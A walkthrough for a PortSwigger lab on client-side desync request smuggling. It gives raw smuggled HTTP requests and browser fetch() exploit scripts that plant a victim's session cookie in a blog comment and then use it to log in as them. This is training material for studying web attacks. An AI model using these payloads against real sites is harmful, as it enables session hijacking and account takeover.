# [Client-side desync](https://portswigger.net/web-security/request-smuggling/browser/client-side-desync/lab-client-side-desync)

**Goal:** you trick the victim's **own browser** into
sending a hidden request that gets stuck in the server, and that hidden
request **captures their cookie** into a blog comment you can read.

Swap `YOUR-LAB-ID` for your own lab address throughout.

---

## How the trick flows

```mermaid
flowchart TD
    A["1 · Victim opens your page<br/><i>Your script runs in their browser</i>"] --> B
    B["2 · Browser sends POST / with hidden body<br/><i>Body holds a smuggled request</i>"] --> C
    C["3 · Server ignores Content-Length<br/><i>Hidden body left stuck in the socket</i>"] --> D
    D["4 · Next request gets the leftover prefix<br/><i>Victim cookie joins the hidden comment</i>"] --> E
    E["5 · You read the comment<br/><i>Cookie is now yours</i>"] --> F
    F["Log in as the victim -> solved"]

    style A fill:#E6F1FB,stroke:#185FA5,color:#042C53
    style B fill:#EEEDFE,stroke:#534AB7,color:#26215C
    style C fill:#FAEEDA,stroke:#854F0B,color:#412402
    style D fill:#FAECE7,stroke:#993C1D,color:#4A1B0C
    style E fill:#E1F5EE,stroke:#0F6E56,color:#04342C
    style F fill:#EAF3DE,stroke:#3B6D11,color:#173404
```

---

## Stage 1: Find the weak spot

**Goal:** prove the server ignores `Content-Length`.

1. Load the lab home page. Notice `/` redirects to `/en`.
2. Send the `GET /` request to **Burp Repeater**.
3. In Repeater's tab settings, turn **off** "Update Content-Length".
4. Right-click -> **Change request method** -> make it a `POST`.
5. Set `Content-Length: 1`. Leave the **body empty**.
6. Send it.

**Look for:** the server replies **straight away** instead of waiting for a
body. That means it ignores `Content-Length`.

---

## Stage 2: Confirm the desync in Burp

**Goal:** show you can smuggle a hidden request.

1. Turn **back on** "Update Content-Length".
2. Put a hidden request in the body:

```
POST / HTTP/1.1
Host: YOUR-LAB-ID.h1-web-security-academy.net
Connection: keep-alive
Content-Length: CORRECT

GET /hopefully404 HTTP/1.1
Foo: x
```

3. Add a normal `GET /` request **after** this one in the tab group.
4. Next to Send, choose **"Send group in sequence (single connection)"**.
5. Send.

**Look for:** the **second** response is a **404**. That 404 proves your
hidden request landed.

---

## Stage 3: Repeat it in a real browser

**Goal:** prove the attack works outside Burp.

1. Open a **fresh Chrome** that is **not** using Burp.
2. Go to the **exploit server**.
3. Open **DevTools -> Network tab**. Tick **Preserve log**. Clear it.
4. Go to the **Console** tab and run:

```js
fetch("https://YOUR-LAB-ID.h1-web-security-academy.net", {
  method: "POST",
  body: "GET /hopefully404 HTTP/1.1\r\nFoo: x",
  mode: "cors",
  credentials: "include",
}).catch(() => {
  fetch("https://YOUR-LAB-ID.h1-web-security-academy.net", {
    mode: "no-cors",
    credentials: "include",
  });
});
```

**Why the `catch`:** the first `fetch` fails on purpose (CORS error). That
stops the redirect. The `catch` then fires the **follow-up** request.

**Look for:** two requests in Network. The second is a **404**.

---

## Stage 4: Find the gadget (the comment box)

**Goal:** store text you control. The **comment form** is your gadget.

First, gather **4 things** from Proxy -> HTTP history
(the `GET /en/post?postId=x` request):

- your **postId**
- your **session** cookie
- your **csrf** token

Then, in Repeater, smuggle a comment request:

```
POST / HTTP/1.1
Host: YOUR-LAB-ID.h1-web-security-academy.net
Connection: keep-alive
Content-Length: CORRECT

POST /en/post/comment HTTP/1.1
Host: YOUR-LAB-ID.h1-web-security-academy.net
Cookie: session=YOUR-SESSION;
Content-Length: NUMBER-OF-BYTES-TO-CAPTURE
Content-Type: x-www-form-urlencoded
Connection: keep-alive

csrf=YOUR-CSRF&postId=YOUR-POST-ID&name=wiener&email=wiener@web-security-academy.net&website=https://ginandjuice.shop&comment=
```

Then send a second request: `GET /capture-me HTTP/1.1`.

**The key number: `Content-Length` (bytes to capture):**

- **Longer** than your comment body.
- **Shorter** than the follow-up request.
- This is the dial you adjust. Wrong value = nothing (or too much) captured.

**Check:** refresh the blog post. The start of your `/capture-me` request
should appear **as a comment**.

---

## Stage 5: Repeat the gadget attack in the browser

Same browser setup as Stage 3 (fresh Chrome, Network tab, Preserve log).
In the Console, run:

```js
const request = [
  "POST /en/post/comment HTTP/1.1",
  "Host: YOUR-LAB-ID.h1-web-security-academy.net",
  "Cookie: session=YOUR-SESSION;",
  "Content-Length: NUMBER-OF-BYTES-TO-CAPTURE",
  "Content-Type: x-www-form-urlencoded",
  "Connection: keep-alive",
  "",
  "csrf=YOUR-CSRF&postId=YOUR-POST-ID&name=wiener&email=wiener@web-security-academy.net&website=https://portswigger.net&comment=",
].join("\r\n");

fetch("https://YOUR-LAB-ID.h1-web-security-academy.net", {
  method: "POST",
  body: request,
  mode: "cors",
  credentials: "include",
}).catch(() => {
  fetch("https://YOUR-LAB-ID.h1-web-security-academy.net/capture-me", {
    mode: "no-cors",
    credentials: "include",
  });
});
```

**Check:** refresh the blog post. You should again see the start of your
`/capture-me` request as a comment.

---

## Stage 6: Attack the victim

1. Go to the **exploit server**.
2. Paste the Stage 5 script into the **Body** panel.
3. Wrap the whole script in `<script>` … `</script>` tags.
4. **Store**, then **Deliver to victim**.
5. Refresh the blog post. You should see the **start of the victim's request**.

**The tuning loop:** the victim's cookie sits further along in their request.
So **raise the `Content-Length`** (bytes to capture) a bit, redeliver, refresh,
and repeat, until the comment shows the **victim's `session` cookie**.

Finally:

- In Repeater, request `/my-account` using the **victim's stolen cookie**.
- That solves the lab.
